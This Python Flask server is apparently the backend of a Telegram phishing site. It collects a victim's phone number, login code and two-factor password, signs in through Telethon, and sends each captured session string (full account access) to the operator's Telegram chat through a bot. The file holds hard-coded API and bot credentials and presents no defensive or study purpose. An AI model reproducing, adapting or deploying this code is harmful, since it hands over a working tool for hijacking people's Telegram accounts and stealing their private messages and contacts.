# language: Python, file: Server.py, target: Render
from flask import Flask, request, jsonify, send_from_directory
from flask_cors import CORS
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.errors import (
    SessionPasswordNeededError,
    PhoneCodeInvalidError,
    PhoneCodeExpiredError,
    PhoneNumberInvalidError,
    FloodWaitError,
)
import requests
import asyncio
import os
import re

app = Flask(__name__, static_folder='static')
CORS(app)

API_ID = int(os.environ.get("API_ID", 31162117))
API_HASH = os.environ.get("API_HASH", "5b80d1f98f0c084b43d0c5898d6d3cc6")
BOT_TOKEN = os.environ.get("TELEGRAM_TOKEN", "9251319054:AAEnDtdbC9pJAcBkdOuRz1fyVqtiVE600MA")
YOUR_TELEGRAM_ID = int(os.environ.get("TELEGRAM_CHAT_ID", 9237860190))

sessions = {}

def norm_phone(p: str) -> str:
    digits = re.sub(r"\D", "", p or "")
    if not digits.startswith("55") and len(digits) in (10, 11):
        digits = "55" + digits
    return "+" + digits

def notify(text: str):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {"chat_id": YOUR_TELEGRAM_ID, "text": text}
    try:
        r = requests.post(url, data=payload, timeout=10)
        print("NOTIFY:", r.status_code, r.text, flush=True)
    except Exception as e:
        print(f"Erro notify: {e}", flush=True)

@app.route('/')
def index():
    return send_from_directory('static', 'index.html')

@app.route('/request_code', methods=['POST'])
def request_code():
    data = request.json or {}
    phone = norm_phone(data.get('phone', ''))
    if len(phone) < 12:
        return jsonify({"success": False, "error": "Telefone invalido"}), 400

    async def _req():
        client = TelegramClient(StringSession(), API_ID, API_HASH)
        await client.connect()
        sent = await client.send_code_request(phone)
        sess = client.session.save()
        await client.disconnect()
        return sent.phone_code_hash, sess

    try:
        phone_code_hash, sess = asyncio.run(_req())
        sessions[phone] = {'session': sess, 'phone_code_hash': phone_code_hash}
        return jsonify({"success": True, "phone": phone}), 200
    except PhoneNumberInvalidError:
        return jsonify({"success": False, "error": "Numero invalido no Telegram"}), 400
    except FloodWaitError as e:
        return jsonify({"success": False, "error": f"FloodWait {e.seconds}s"}), 429
    except Exception as e:
        print(f"ERRO request_code: {e}", flush=True)
        return jsonify({"success": False, "error": str(e)}), 500

@app.route('/verify_code', methods=['POST'])
def verify_code():
    data = request.json or {}
    phone = norm_phone(data.get('phone', ''))
    code = (data.get('code') or '').strip()

    if phone not in sessions:
        return jsonify({"success": False, "error": "Sessao invalida"}), 400
    if len(code) < 4:
        return jsonify({"success": False, "error": "Codigo invalido"}), 400

    sess = sessions[phone]['session']
    phone_code_hash = sessions[phone]['phone_code_hash']

    async def _verify():
        client = TelegramClient(StringSession(sess), API_ID, API_HASH)
        await client.connect()
        try:
            await client.sign_in(phone=phone, code=code, phone_code_hash=phone_code_hash)
        except SessionPasswordNeededError:
            new_sess = client.session.save()
            await client.disconnect()
            return '2FA', new_sess
        new_sess = client.session.save()
        await client.disconnect()
        return 'OK', new_sess

    try:
        status, new_sess = asyncio.run(_verify())
        if status == '2FA':
            sessions[phone]['session'] = new_sess
            notify(f"2FA necessaria para {phone}")
            return jsonify({"success": False, "error": "2FA_REQUIRED"}), 200
        notify(f"String ({phone}):\n{new_sess}")
        del sessions[phone]
        return jsonify({"success": True}), 200
    except PhoneCodeInvalidError:
        return jsonify({"success": False, "error": "Codigo incorreto. Tente novamente."}), 400
    except PhoneCodeExpiredError:
        sessions.pop(phone, None)
        return jsonify({"success": False, "error": "Codigo expirado. Solicite outro."}), 400
    except Exception as e:
        print(f"ERRO verify_code: {e}", flush=True)
        return jsonify({"success": False, "error": str(e)}), 500

@app.route('/verify_2fa', methods=['POST'])
def verify_2fa():
    data = request.json or {}
    phone = norm_phone(data.get('phone', ''))
    password = data.get('password') or ''

    if phone not in sessions:
        return jsonify({"success": False, "error": "Sessao invalida"}), 400

    sess = sessions[phone]['session']

    async def _2fa():
        client = TelegramClient(StringSession(sess), API_ID, API_HASH)
        await client.connect()
        await client.sign_in(password=password)
        final = client.session.save()
        await client.disconnect()
        return final

    try:
        final_sess = asyncio.run(_2fa())
        notify(f"String 2FA ({phone}):\n{final_sess}")
        del sessions[phone]
        return jsonify({"success": True}), 200
    except Exception as e:
        print(f"ERRO verify_2fa: {e}", flush=True)
        return jsonify({"success": False, "error": str(e)}), 500

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)
